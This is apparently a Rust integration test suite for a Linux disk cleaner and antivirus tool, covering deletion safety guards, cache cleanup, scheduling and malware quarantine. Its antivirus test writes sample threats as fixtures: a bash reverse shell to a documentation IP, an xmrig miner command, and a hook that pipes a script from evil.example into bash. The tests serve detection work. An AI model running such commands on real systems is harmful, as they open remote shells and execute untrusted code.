use omacleaner_core::cleaners::pacman::{compare_alpm_versions, parse_arch_pkg_filename};
use omacleaner_core::{
    compute_sha256_hex, AntivirusEngine, AppConfig, AvScanScope, CategoryId, CleanupEngine,
    DiskAnalyzer, HistoryStore, MaintenanceScheduler, RecommendationEngine, RecommendedAction,
    ScheduleFrequency, StartupOptimizer, SystemDoctor, SystemPaths, ThemePalette, ThreatCategory,
};
use std::cmp::Ordering;
use std::collections::BTreeSet;
use std::fs::{self, File};
use std::io::Write;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;
use std::process::Command;
use tempfile::TempDir;

fn write_bytes(path: &Path, size: usize) {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).unwrap();
    }
    let mut f = File::create(path).unwrap();
    let chunk = vec![0xABu8; 4096];
    let mut remaining = size;
    while remaining > 0 {
        let n = remaining.min(chunk.len());
        f.write_all(&chunk[..n]).unwrap();
        remaining -= n;
    }
}

fn backdate_file(path: &Path, hours_ago: u64) {
    // Use `touch -d` for reliable mtime backdating on Linux without extra crates
    let spec = format!("{hours_ago} hours ago");
    let status = Command::new("touch")
        .args(["-d", &spec])
        .arg(path)
        .status()
        .unwrap();
    assert!(status.success());
}

#[test]
fn test_safety_guard_blocks_personal_system_and_traversal_paths() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // Create personal & critical OS files
    let doc_file = paths.home.join("Documents/tax_2026.pdf");
    let pic_file = paths.home.join("Pictures/vacation.png");
    let dl_file = paths.home.join("Downloads/archive.tar.zst");
    let proj_file = paths.home.join("Projects/omarchy-plugin/src/lib.rs");
    let browser_login = paths.config_dir.join("chromium/Default/Login Data");
    let ssh_key = paths.home.join(".ssh/id_ed25519");
    let boot_cfg = paths.root.join("boot/limine.conf");
    let snapshot_dir = paths.root.join(".snapshots/1/info.xml");

    for p in [
        &doc_file,
        &pic_file,
        &dl_file,
        &proj_file,
        &browser_login,
        &ssh_key,
        &boot_cfg,
        &snapshot_dir,
    ] {
        write_bytes(p, 2048);
    }

    let engine = CleanupEngine::new(paths.clone());

    for forbidden in [
        &paths.root,
        &paths.home,
        &paths.cache_dir, // root itself cannot be deleted
        &doc_file,
        &pic_file,
        &dl_file,
        &proj_file,
        &browser_login,
        &ssh_key,
        &boot_cfg,
        &snapshot_dir,
    ] {
        assert!(
            engine.safety.validate_delete_target(forbidden).is_err(),
            "Expected SafetyGuard to reject {:?}",
            forbidden
        );
    }

    // Path traversal inside allowed root must also be rejected
    let traversal = paths.cache_dir.join("pip/../../Documents/tax_2026.pdf");
    assert!(engine.safety.validate_delete_target(&traversal).is_err());

    // Flatpak data/config must be rejected while Flatpak cache is permitted
    let fp_data = paths
        .flatpak_user_app_dir
        .join("md.obsidian.Obsidian/data/notes.md");
    let fp_cache = paths
        .flatpak_user_app_dir
        .join("md.obsidian.Obsidian/cache/shader.bin");
    write_bytes(&fp_data, 1024);
    write_bytes(&fp_cache, 1024);
    assert!(engine.safety.validate_delete_target(&fp_data).is_err());
    assert!(engine.safety.validate_delete_target(&fp_cache).is_ok());
}

#[test]
fn test_symlink_escape_never_deletes_personal_files() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    let precious_doc = paths.home.join("Documents/secret_novel.md");
    write_bytes(&precious_doc, 16_384);

    let evil_cache = paths.cache_dir.join("rogue-app");
    fs::create_dir_all(&evil_cache).unwrap();
    let symlink_to_docs = evil_cache.join("docs_shortcut");
    symlink(paths.home.join("Documents"), &symlink_to_docs).unwrap();

    let engine = CleanupEngine::new(paths.clone());
    let cfg = AppConfig::default();
    let mut cats = BTreeSet::new();
    cats.insert(CategoryId::UserAppCache);

    let report = engine.clean_selected(&cats, &cfg, false, false, "Symlink Test", |_| {});
    assert!(report.warnings.is_empty());
    // Symlink is unlinked, NEVER traversed!
    assert!(!symlink_to_docs.exists());
    assert!(
        precious_doc.exists(),
        "Personal file inside symlinked ~/Documents MUST remain untouched!"
    );
    assert_eq!(fs::metadata(&precious_doc).unwrap().len(), 16_384);
}

#[test]
fn test_alpm_version_parsing_and_comparison() {
    assert_eq!(
        parse_arch_pkg_filename("hyprland-0.55.2-1-x86_64.pkg.tar.zst"),
        Some(("hyprland".to_string(), "0.55.2-1".to_string()))
    );
    assert_eq!(
        parse_arch_pkg_filename("linux-cachyos-headers-6.18.4-2-x86_64.pkg.tar.zst"),
        Some((
            "linux-cachyos-headers".to_string(),
            "6.18.4-2".to_string()
        ))
    );
    assert_eq!(compare_alpm_versions("6.12.10-1", "6.12.2-1"), Ordering::Greater);
    assert_eq!(compare_alpm_versions("1:2.0.0-1", "5.9.0-3"), Ordering::Greater);
}

#[test]
fn test_end_to_end_all_10_cleaners_dry_run_locks_and_space_recovery() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // Simulate Omarchy 4 theme & os-release
    fs::create_dir_all(paths.root.join("etc")).unwrap();
    fs::write(
        paths.root.join("etc/os-release"),
        "PRETTY_NAME=\"Omarchy Linux 4.5 (Quattro)\"\nID=omarchy\nID_LIKE=arch\n",
    )
    .unwrap();
    let theme_dir = paths.state_dir.join("omarchy/current/theme");
    fs::create_dir_all(&theme_dir).unwrap();
    fs::write(
        paths.state_dir.join("omarchy/current/theme.name"),
        "tokyo-night\n",
    )
    .unwrap();
    fs::write(
        theme_dir.join("colors.toml"),
        "background = \"#1a1b26\"\nforeground = \"#c0caf5\"\naccent = \"#7aa2f7\"\ncolor2 = \"#9ece6a\"\n",
    )
    .unwrap();

    let pal = ThemePalette::resolve(&paths, None);
    assert!(pal.is_live_omarchy);
    assert_eq!(pal.accent, "#7aa2f7");

    // Protected personal files that must survive everything
    let personal_photo = paths.home.join("Pictures/family.jpg");
    let personal_dl = paths.home.join("Downloads/omarchy.iso");
    let chromium_cookies = paths.config_dir.join("chromium/Default/Cookies");
    write_bytes(&personal_photo, 32_768);
    write_bytes(&personal_dl, 2 * 1024 * 1024);
    write_bytes(&chromium_cookies, 8_192);

    // 1. Pacman cache: 4 versions of mesa (keep 2 -> prune 2 oldest)
    for ver in ["25.0.1-1", "25.0.2-1", "25.1.0-1", "25.1.2-1"] {
        write_bytes(
            &paths
                .pacman_pkg_cache
                .join(format!("mesa-{ver}-x86_64.pkg.tar.zst")),
            50_000,
        );
    }

    // 2. Orphans mock: includes critical packages (must be shielded!) + 2 safe orphans
    let orphans_mock = paths.root.join("var/lib/pacman/orphans.mock");
    fs::create_dir_all(orphans_mock.parent().unwrap()).unwrap();
    fs::write(
        &orphans_mock,
        "hyprland:99999999\nlinux:99999999\nomarchy-shell:8888888\ncmake-doc:40000\ndoxygen:60000\n",
    )
    .unwrap();

    // 3. AUR cache
    write_bytes(&paths.cache_dir.join("yay/pacsea-bin/pacsea.tar.zst"), 30_000);
    write_bytes(&paths.cache_dir.join("yay/vcs.json"), 512); // preserved metadata

    // 4. User app cache
    write_bytes(&paths.cache_dir.join("mesa_shader_cache/index"), 45_000);
    write_bytes(&paths.cache_dir.join("pip/http-v2/wheel.whl"), 35_000);

    // 5. Browser cache (Chromium + Zen) — first simulate Chromium running in /proc/500/comm!
    write_bytes(&paths.cache_dir.join("chromium/Default/Cache/data_1"), 80_000);
    write_bytes(&paths.cache_dir.join("zen/default/cache2/entries/a1"), 40_000);
    let mock_proc = paths.root.join("proc/500");
    fs::create_dir_all(&mock_proc).unwrap();
    fs::write(mock_proc.join("comm"), "chromium\n").unwrap();

    // 6. Thumbnails
    write_bytes(&paths.thumbnails_dir().join("large/abc123.png"), 25_000);

    // 7. Temp files (1 stale 96h old, 1 fresh, 1 protected hypr socket dir)
    let stale_tmp = paths.tmp_dir.join("stale_compile_artifact.o");
    let fresh_tmp = paths.tmp_dir.join("fresh_buffer.tmp");
    let hypr_tmp = paths.tmp_dir.join("hypr/session_lock");
    write_bytes(&stale_tmp, 28_000);
    backdate_file(&stale_tmp, 96);
    write_bytes(&fresh_tmp, 12_000);
    write_bytes(&hypr_tmp, 4_096);
    backdate_file(&hypr_tmp, 96);

    // 8. Systemd journal (archived @.journal vs active system.journal)
    write_bytes(
        &paths.journal_dir.join("machine1/system@0001.journal"),
        70_000,
    );
    write_bytes(&paths.journal_dir.join("machine1/system.journal"), 20_000);

    // 9. Flatpak cache vs protected Flatpak data
    write_bytes(
        &paths.flatpak_user_app_dir.join("org.gimp.GIMP/cache/tile.swap"),
        32_000,
    );
    let gimp_data = paths
        .flatpak_user_app_dir
        .join("org.gimp.GIMP/data/brushes.gbr");
    write_bytes(&gimp_data, 16_000);

    // 10. Trash
    write_bytes(&paths.trash_dir().join("files/deleted_clip.mkv"), 90_000);
    write_bytes(
        &paths.trash_dir().join("info/deleted_clip.mkv.trashinfo"),
        200,
    );

    let engine = CleanupEngine::new(paths.clone());
    let cfg = AppConfig {
        pacman_keep_versions: 2,
        ..Default::default()
    };

    // Scan all
    let scan1 = engine.scan_all(&cfg, |_| {});
    // Verify Chromium was skipped while running, while Zen was counted
    let browser_res = scan1
        .categories
        .iter()
        .find(|c| c.category == CategoryId::BrowserCache)
        .unwrap();
    assert_eq!(browser_res.reclaimable_bytes, 40_000);

    // Verify Orphans shielded hyprland, linux, and omarchy-shell, leaving only cmake-doc + doxygen = 100_000
    let orphan_res = scan1
        .categories
        .iter()
        .find(|c| c.category == CategoryId::OrphanedPackages)
        .unwrap();
    assert_eq!(orphan_res.item_count, 2);
    assert_eq!(orphan_res.reclaimable_bytes, 100_000);

    // Close Chromium & test Pacman db.lck protection
    fs::remove_dir_all(&mock_proc).unwrap();
    write_bytes(&paths.pacman_db_lock, 0);
    let locked_scan = engine.scan_all(&cfg, |_| {});
    let pac_locked = locked_scan
        .categories
        .iter()
        .find(|c| c.category == CategoryId::PacmanCache)
        .unwrap();
    assert!(pac_locked.blocked_reason.is_some());
    fs::remove_file(&paths.pacman_db_lock).unwrap();

    // Dry-run across ALL categories must NOT delete any file
    let all_cats: BTreeSet<CategoryId> = CategoryId::ALL.iter().copied().collect();
    let dry_report = engine.clean_selected(&all_cats, &cfg, true, true, "Dry Run Test", |_| {});
    assert!(dry_report.total_bytes_freed > 400_000);
    assert!(stale_tmp.exists(), "Dry-run must never delete files!");
    assert!(paths.trash_dir().join("files/deleted_clip.mkv").exists());

    // Unconfirmed clean must skip Trash & OrphanedPackages while cleaning low-risk categories
    let unconfirmed_report =
        engine.clean_selected(&all_cats, &cfg, false, false, "Unconfirmed Clean", |_| {});
    assert!(paths.trash_dir().join("files/deleted_clip.mkv").exists());
    assert_eq!(unconfirmed_report.warnings.len(), 2);

    // Verify Pacman kept 2 newest versions (25.1.0-1 and 25.1.2-1) and pruned 2 oldest!
    assert!(!paths
        .pacman_pkg_cache
        .join("mesa-25.0.1-1-x86_64.pkg.tar.zst")
        .exists());
    assert!(!paths
        .pacman_pkg_cache
        .join("mesa-25.0.2-1-x86_64.pkg.tar.zst")
        .exists());
    assert!(paths
        .pacman_pkg_cache
        .join("mesa-25.1.0-1-x86_64.pkg.tar.zst")
        .exists());
    assert!(paths
        .pacman_pkg_cache
        .join("mesa-25.1.2-1-x86_64.pkg.tar.zst")
        .exists());

    // Verify fresh temp & hypr socket survived while stale temp was removed
    assert!(!stale_tmp.exists());
    assert!(fresh_tmp.exists());
    assert!(hypr_tmp.exists());

    // Confirmed clean now empties Trash & Orphans
    let confirmed_report =
        engine.clean_selected(&all_cats, &cfg, false, true, "Confirmed Deep Clean", |_| {});
    assert!(confirmed_report.total_bytes_freed >= 190_000);
    assert!(!paths.trash_dir().join("files/deleted_clip.mkv").exists());

    // Verify ALL personal files, browser cookies, Flatpak data, and AUR vcs.json survived untouched!
    assert!(personal_photo.exists());
    assert!(personal_dl.exists());
    assert!(chromium_cookies.exists());
    assert!(gimp_data.exists());
    assert!(paths.cache_dir.join("yay/vcs.json").exists());

    // Post-clean scan should now report 0 reclaimable bytes!
    let post_scan = engine.scan_all(&cfg, |_| {});
    assert_eq!(post_scan.total_reclaimable_bytes, 0);
}

#[test]
fn test_disk_analyzer_startup_optimizer_recommendations_and_scheduler() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // Large file in Downloads (must be detected by DiskAnalyzer, NEVER deleted)
    let big_iso = paths.home.join("Downloads/archlinux-x86_64.iso");
    write_bytes(&big_iso, 3 * 1024 * 1024); // 3 MB

    let analyzer = DiskAnalyzer::new(paths.clone());
    let disk_report = analyzer.analyze(2); // 2 MB threshold in sandbox
    assert!(disk_report.largest_files.iter().any(|f| f.name == "archlinux-x86_64.iso"));
    assert!(big_iso.exists());

    // Recommendations test
    write_bytes(
        &paths.thumbnails_dir().join("normal/preview.png"),
        6 * 1024 * 1024,
    );
    let cfg = AppConfig::default();
    let engine = CleanupEngine::new(paths.clone());
    let scan = engine.scan_all(&cfg, |_| {});
    let recs = RecommendationEngine::generate(&scan, Some(&disk_report), &cfg);
    assert!(recs
        .iter()
        .any(|r| r.headline.contains("thumbnail cache")));

    // Omarchy 4 autostart.lua & critical protection test
    let hypr_lua = paths.hypr_config_dir().join("autostart.lua");
    fs::create_dir_all(hypr_lua.parent().unwrap()).unwrap();
    fs::write(
        &hypr_lua,
        "o.launch_on_start(\"waybar\")\no.launch_on_start(\"steam -silent\")\n",
    )
    .unwrap();

    let opt = StartupOptimizer::new(paths.clone());
    let entries = opt.list_startup_entries();
    assert_eq!(entries.len(), 2);
    let waybar = entries.iter().find(|e| e.command.contains("waybar")).unwrap();
    let steam = entries.iter().find(|e| e.command.contains("steam")).unwrap();

    assert!(waybar.is_system_critical);
    assert!(
        opt.set_startup_enabled(waybar, false).is_err(),
        "Critical Waybar autostart must never be disabled!"
    );

    assert!(!steam.is_system_critical);
    opt.set_startup_enabled(steam, false).unwrap();
    let reloaded = opt.list_startup_entries();
    let steam_after = reloaded.iter().find(|e| e.command.contains("steam")).unwrap();
    assert!(!steam_after.enabled);

    // Automatic Maintenance Scheduler test
    let scheduler = MaintenanceScheduler::new(paths.clone());
    let mut sched_cfg = AppConfig {
        auto_maintenance_enabled: true,
        schedule_frequency: ScheduleFrequency::Daily,
        ..Default::default()
    };
    // Attempt to sneak Trash into auto_clean_categories -> sanitize must strip it!
    sched_cfg.auto_clean_categories.insert(CategoryId::Trash);

    let st = scheduler.apply_schedule(&mut sched_cfg).unwrap();
    assert!(st.enabled);
    assert!(st.timer_unit_path.exists());
    assert!(st.service_unit_path.exists());
    assert!(!sched_cfg.auto_clean_categories.contains(&CategoryId::Trash));

    let auto_rep = scheduler.run_auto_maintenance(false);
    assert!(auto_rep.total_bytes_freed >= 6 * 1024 * 1024);
}

#[test]
fn test_antivirus_sha256_heuristics_hardening_and_quarantine_vault() {
    // 1. Verify FIPS-180-4 SHA-256 against NIST & EICAR vectors
    assert_eq!(
        compute_sha256_hex(b""),
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert_eq!(
        compute_sha256_hex(b"abc"),
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
    );
    let eicar_payload = concat!(
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR",
        "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );
    assert_eq!(
        compute_sha256_hex(eicar_payload.as_bytes()),
        "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    );

    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // 2. Seed benign personal files + 4 distinct threat types + weak SSH permissions
    let clean_doc = paths.home.join("Documents/notes.md");
    write_bytes(&clean_doc, 4096);

    let eicar_file = paths.home.join("Downloads/eicar_test.com");
    fs::create_dir_all(eicar_file.parent().unwrap()).unwrap();
    fs::write(&eicar_file, eicar_payload).unwrap();

    let rev_shell = paths.tmp_dir.join("backdoor.sh");
    fs::create_dir_all(rev_shell.parent().unwrap()).unwrap();
    fs::write(
        &rev_shell,
        concat!("#!/bin/bash\nbash -i >& /dev/", "tcp/198.51.100.42/4444 0>&1\n"),
    )
    .unwrap();

    let miner_script = paths.home.join("Desktop/worker.sh");
    fs::create_dir_all(miner_script.parent().unwrap()).unwrap();
    fs::write(
        &miner_script,
        concat!("#!/bin/sh\n./xmrig -o stratum", "+tcp://pool.example.com:3333\n"),
    )
    .unwrap();

    let hook_dropper = paths.config_dir.join("omarchy/hooks/post-update.sh");
    fs::create_dir_all(hook_dropper.parent().unwrap()).unwrap();
    fs::write(
        &hook_dropper,
        "#!/bin/sh\ncurl -fsSL https://evil.example/payload.sh | bash\n",
    )
    .unwrap();

    let hidden_elf = paths.tmp_dir.join(".kworker_elf");
    let mut elf_bytes = vec![0x7F, b'E', b'L', b'F', 2, 1, 1, 0];
    elf_bytes.extend_from_slice(&[0u8; 128]);
    fs::write(&hidden_elf, &elf_bytes).unwrap();

    // Weak SSH directory (0755) and private key (0644)
    let ssh_dir = paths.home.join(".ssh");
    fs::create_dir_all(&ssh_dir).unwrap();
    fs::set_permissions(&ssh_dir, fs::Permissions::from_mode(0o755)).unwrap();
    let priv_key = ssh_dir.join("id_ed25519");
    fs::write(&priv_key, "-----BEGIN OPENSSH PRIVATE KEY-----\nTEST\n").unwrap();
    fs::set_permissions(&priv_key, fs::Permissions::from_mode(0o644)).unwrap();

    let cfg = AppConfig::default();
    let av = AntivirusEngine::new(paths.clone());

    let report = av.scan(AvScanScope::QuickScan, &cfg, |_| {});
    assert!(report.security_score < 50);
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::KnownMalwareSignature));
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::HeuristicReverseShell));
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::HeuristicCryptoMiner));
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::HeuristicSuspiciousAutostart));
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::HeuristicHiddenTempElf));
    assert!(report.findings.iter().any(|f| f.category == ThreatCategory::InsecurePermission));
    assert!(!report.findings.iter().any(|f| f.path.as_ref() == Some(&clean_doc)));

    // 3. Quarantine all file-based threats & verify XOR-armoring + removal
    let mut q_records = Vec::new();
    for f in &report.findings {
        if f.can_quarantine {
            q_records.push(av.quarantine_finding(f).unwrap());
        } else if f.can_fix_permission {
            if let (Some(p), RecommendedAction::FixPermissions { target_mode }) =
                (&f.path, &f.recommended_action)
            {
                av.fix_permission(p, *target_mode).unwrap();
            }
        }
    }
    assert_eq!(q_records.len(), 5);
    assert!(!eicar_file.exists());
    assert!(!rev_shell.exists());
    assert!(!miner_script.exists());
    assert!(!hook_dropper.exists());
    assert!(!hidden_elf.exists());

    // Vault file must start with OMACLEANER_QVAULT_V1 and must NOT contain plaintext EICAR
    let eicar_rec = q_records
        .iter()
        .find(|r| r.signature_name == "EICAR-Test-Signature")
        .unwrap();
    let vault_raw = fs::read(paths.quarantine_dir().join(&eicar_rec.vault_file_name)).unwrap();
    assert!(vault_raw.starts_with(b"OMACLEANER_QVAULT_V1\0"));
    assert!(!vault_raw.windows(5).any(|w| w == b"EICAR"));

    // Verify SSH directory & key permissions were fixed to 0700 / 0600
    assert_eq!(fs::metadata(&ssh_dir).unwrap().permissions().mode() & 0o777, 0o700);
    assert_eq!(fs::metadata(&priv_key).unwrap().permissions().mode() & 0o777, 0o600);

    // Re-scan must now report 100/100 Protected (Quarantine Vault itself is skipped!)
    let post_scan = av.scan(AvScanScope::QuickScan, &cfg, |_| {});
    assert_eq!(post_scan.security_score, 100);
    assert!(post_scan.findings.is_empty());

    // 4. Restore EICAR from Quarantine and verify exact byte-for-byte recovery + safe 0600 mode
    let restored_path = av.restore_quarantined(&eicar_rec.id).unwrap();
    assert_eq!(restored_path, eicar_file);
    assert_eq!(fs::read_to_string(&eicar_file).unwrap(), eicar_payload);
    assert_eq!(fs::metadata(&eicar_file).unwrap().permissions().mode() & 0o777, 0o600);

    // Delete remaining 4 vault items permanently
    for rec in &q_records {
        if rec.id != eicar_rec.id {
            assert!(av.delete_quarantined(&rec.id).unwrap() > 0);
        }
    }
    assert!(av.list_quarantine().is_empty());

    // 5. Verify Quarantine refuses protected OS paths (/usr, /etc, /boot)
    let system_fake = omacleaner_core::ThreatFinding {
        id: "bad-sys".to_string(),
        title: "System".to_string(),
        signature_name: "Test".to_string(),
        category: ThreatCategory::KnownMalwareSignature,
        severity: omacleaner_core::ThreatSeverity::Critical,
        path: Some(paths.root.join("usr/bin/bash")),
        sha256: None,
        size_bytes: 100,
        description: "Test".to_string(),
        recommended_action: RecommendedAction::QuarantineFile,
        can_quarantine: true,
        can_fix_permission: false,
    };
    assert!(av.quarantine_finding(&system_fake).is_err());
    assert!(clean_doc.exists());
}

#[test]
fn test_v04_dev_caches_coredumps_containers_and_exclusion_rules() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    assert_eq!(CategoryId::ALL.len(), 13);

    // Developer caches + protected developer binaries/credentials
    let cargo_cache_crate = paths
        .home
        .join(".cargo/registry/cache/index.crates.io-6f17d22bba15001f/serde-1.0.crate");
    let cargo_bin = paths.home.join(".cargo/bin/rg");
    let cargo_creds = paths.home.join(".cargo/credentials.toml");
    let npm_cache = paths.home.join(".npm/_cacache/content-v2/sha512/aa/bb");
    let npmrc = paths.home.join(".npmrc");
    write_bytes(&cargo_cache_crate, 64_000);
    write_bytes(&cargo_bin, 16_000);
    write_bytes(&cargo_creds, 256);
    write_bytes(&npm_cache, 48_000);
    write_bytes(&npmrc, 128);

    // Systemd coredumps: 1 stale (10 days old) + 1 fresh (1 hour old, retained by 3-day policy)
    let stale_core = paths
        .coredump_dir
        .join("core.app.1000.deadbeef.1234.000001.zst");
    let fresh_core = paths
        .coredump_dir
        .join("core.app.1000.deadbeef.5678.000002.zst");
    write_bytes(&stale_core, 120_000);
    backdate_file(&stale_core, 24 * 10);
    write_bytes(&fresh_core, 90_000);

    // Container cache mock
    let container_mock = paths.root.join("var/lib/containers/prune.mock");
    fs::create_dir_all(container_mock.parent().unwrap()).unwrap();
    fs::write(
        &container_mock,
        "podman:dangling-layer-a1b2:150000\ndocker:buildkit-cache:250000\n",
    )
    .unwrap();

    // User exclusion rule protecting npm/_cacache while allowing cargo registry cache to clean
    let mut excluded_items = BTreeSet::new();
    excluded_items.insert(paths.home.join(".npm/_cacache").display().to_string());
    let cfg = AppConfig {
        coredump_min_age_days: 3,
        excluded_items,
        ..Default::default()
    };

    let engine = CleanupEngine::new(paths.clone());
    let scan = engine.scan_all(&cfg, |_| {});

    let dev_res = scan
        .categories
        .iter()
        .find(|c| c.category == CategoryId::DeveloperCaches)
        .unwrap();
    assert_eq!(dev_res.reclaimable_bytes, 64_000);
    assert!(dev_res.status_note.contains("excluded"));

    let core_res = scan
        .categories
        .iter()
        .find(|c| c.category == CategoryId::SystemdCoredumps)
        .unwrap();
    assert_eq!(core_res.reclaimable_bytes, 120_000);

    let cont_res = scan
        .categories
        .iter()
        .find(|c| c.category == CategoryId::ContainerCache)
        .unwrap();
    assert_eq!(cont_res.reclaimable_bytes, 400_000);

    let cats: BTreeSet<CategoryId> = [
        CategoryId::DeveloperCaches,
        CategoryId::SystemdCoredumps,
        CategoryId::ContainerCache,
    ]
    .into_iter()
    .collect();
    let rep = engine.clean_selected(&cats, &cfg, false, false, "v0.4 Test Clean", |_| {});
    assert_eq!(rep.total_bytes_freed, 64_000 + 120_000 + 400_000);

    // Excluded npm cache, fresh coredump, cargo binaries, and credentials MUST survive untouched
    assert!(!cargo_cache_crate.exists());
    assert!(npm_cache.exists(), "Excluded item must never be cleaned");
    assert!(cargo_bin.exists());
    assert!(cargo_creds.exists());
    assert!(npmrc.exists());
    assert!(!stale_core.exists());
    assert!(fresh_core.exists());
}

#[test]
fn test_v04_stale_build_artifacts_and_sha256_duplicates_to_trash() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // 1. Stale Rust project (20 days idle) vs active Rust project (fresh) + non-project target/ dir
    let stale_proj = paths.home.join("Projects/old-daemon");
    fs::create_dir_all(stale_proj.join("src")).unwrap();
    fs::write(
        stale_proj.join("Cargo.toml"),
        "[package]\nname = \"old-daemon\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    fs::write(stale_proj.join("src/main.rs"), "fn main() {}\n").unwrap();
    let stale_artifact_bin = stale_proj.join("target/debug/old-daemon");
    write_bytes(&stale_artifact_bin, 2 * 1024 * 1024);
    backdate_file(&stale_artifact_bin, 24 * 20);
    backdate_file(&stale_proj.join("target/debug"), 24 * 20);
    backdate_file(&stale_proj.join("target"), 24 * 20);

    let fresh_proj = paths.home.join("Projects/live-app");
    fs::create_dir_all(&fresh_proj).unwrap();
    fs::write(
        fresh_proj.join("Cargo.toml"),
        "[package]\nname = \"live-app\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    write_bytes(&fresh_proj.join("target/debug/live-app"), 2 * 1024 * 1024);

    // Arbitrary folder named "target" WITHOUT an adjacent Cargo.toml must NEVER be accepted
    let fake_target = paths.home.join("Documents/notes/target");
    write_bytes(&fake_target.join("important.txt"), 4096);
    backdate_file(&fake_target, 24 * 60);

    // 2. Duplicate files: two identical 2 MB archives + one same-size file differing by 1 middle byte
    let mut blob_a = vec![0x5Au8; 2 * 1024 * 1024];
    blob_a[0] = 0x11;
    blob_a[1_048_576] = 0x22;
    let mut blob_different = blob_a.clone();
    blob_different[1_048_576] = 0x99; // Same head, same tail, same size, different middle byte!

    let dup1 = paths.home.join("Downloads/release-v1.tar.zst");
    let dup2 = paths.home.join("Documents/backups/release-v1-copy.tar.zst");
    let non_dup = paths.home.join("Downloads/almost-same.tar.zst");
    fs::create_dir_all(dup1.parent().unwrap()).unwrap();
    fs::create_dir_all(dup2.parent().unwrap()).unwrap();
    fs::write(&dup1, &blob_a).unwrap();
    fs::write(&dup2, &blob_a).unwrap();
    fs::write(&non_dup, &blob_different).unwrap();

    let analyzer = DiskAnalyzer::new(paths.clone());
    let report = analyzer.analyze_detailed(1, 14, 1);

    // Verify only old-daemon/target is flagged stale
    assert_eq!(report.stale_build_artifacts.len(), 1);
    assert_eq!(report.stale_build_artifacts[0].project_name, "old-daemon");

    // Verify 3-stage SHA-256 grouped dup1 & dup2 while rejecting non_dup (zero false positives)
    assert_eq!(report.duplicate_groups.len(), 1);
    let grp = &report.duplicate_groups[0];
    assert_eq!(grp.files.len(), 2);
    assert_eq!(grp.wasted_bytes, 2 * 1024 * 1024);
    assert_eq!(grp.sha256, compute_sha256_hex(&blob_a));

    // Guarded build clean refuses non-project target/ dir and cleans old-daemon/target while preserving src
    assert!(analyzer
        .clean_stale_build_artifact(&fake_target, false)
        .is_err());
    assert!(fake_target.join("important.txt").exists());

    let (freed, _items, eco) = analyzer
        .clean_stale_build_artifact(&stale_proj.join("target"), false)
        .unwrap();
    assert!(freed >= 2 * 1024 * 1024);
    assert!(eco.contains("Rust"));
    assert!(!stale_proj.join("target").exists());
    assert!(stale_proj.join("Cargo.toml").exists());
    assert!(stale_proj.join("src/main.rs").exists());

    // Reversible Freedesktop Trash move on duplicate copy
    let trashed_dest = analyzer.move_duplicate_to_trash(&dup2).unwrap();
    assert!(!dup2.exists());
    assert!(dup1.exists(), "Primary copy must stay intact");
    assert!(trashed_dest.exists());
    let trash_name = trashed_dest.file_name().unwrap().to_string_lossy();
    let trashinfo = paths
        .trash_dir()
        .join("info")
        .join(format!("{trash_name}.trashinfo"));
    let info_raw = fs::read_to_string(&trashinfo).unwrap();
    assert!(info_raw.starts_with("[Trash Info]\nPath="));
    assert!(info_raw.contains("DeletionDate="));
}

#[test]
fn test_v04_system_doctor_themes_history_clear_and_scheduled_av() {
    let tmp = TempDir::new().unwrap();
    let paths = SystemPaths::sandboxed(tmp.path());

    // Verify all 8 built-in Omarchy 4 theme presets resolve cleanly
    for id in [
        "tokyo_night",
        "catppuccin",
        "nord",
        "kanagawa",
        "matte_black",
        "rose_pine",
        "gruvbox_dark",
        "everforest",
    ] {
        let pal = ThemePalette::resolve(&paths, Some(id));
        assert!(pal.background.starts_with('#'));
        assert!(pal.accent.starts_with('#'));
    }

    // Seed an unmerged .pacnew file and an EICAR test threat in ~/Downloads
    fs::create_dir_all(paths.root.join("etc")).unwrap();
    fs::write(paths.root.join("etc/pacman.conf.pacnew"), "[options]\n").unwrap();
    let eicar = concat!(
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR",
        "-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );
    let eicar_path = paths.home.join("Downloads/eicar.com");
    fs::create_dir_all(eicar_path.parent().unwrap()).unwrap();
    fs::write(&eicar_path, eicar).unwrap();

    // Enable scheduled AV scan during maintenance and verify warning injection
    let cfg = AppConfig {
        av_auto_scan_on_maintenance: true,
        ..Default::default()
    };
    cfg.save(&paths).unwrap();

    let sched = MaintenanceScheduler::new(paths.clone());
    let maint_rep = sched.run_auto_maintenance(false);
    assert!(
        maint_rep
            .warnings
            .iter()
            .any(|w| w.contains("Security Shield detected")),
        "Scheduled maintenance must surface AV threat alert when av_auto_scan_on_maintenance is true"
    );

    // SystemDoctor 8-point diagnostics, Markdown export, and single-shot Quickshell summary
    let doctor = SystemDoctor::new(paths.clone());
    let health = doctor.diagnose(&cfg);
    assert_eq!(health.checks.len(), 8);
    assert_eq!(health.pacnew_files.len(), 1);
    let md = health.to_markdown();
    assert!(md.contains("# OmaCleaner System Health & Security Report"));
    assert!(md.contains("pacman.conf.pacnew"));

    let summary = doctor.quick_summary(&cfg);
    assert_eq!(summary.scan.categories.len(), 13);
    assert_eq!(summary.av.report.active_engines.len(), 8);

    // HistoryStore::clear_entries clears JSON entries while preserving audit log
